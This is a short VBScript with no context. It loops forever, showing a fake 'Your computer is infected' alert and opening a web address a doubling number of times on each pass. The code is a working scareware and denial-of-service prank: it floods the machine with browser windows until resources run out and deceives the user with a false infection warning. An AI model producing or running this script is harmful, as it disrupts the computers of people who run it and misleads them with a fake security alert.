Set s = CreateObject("WScript.Shell")
n = 2
Do
  MsgBox "Your computer is infected", 16, "Alert"
  For i = 1 To n
    s.Run "https://www.example.net/a"
  Next
  n = n * 2
Loop
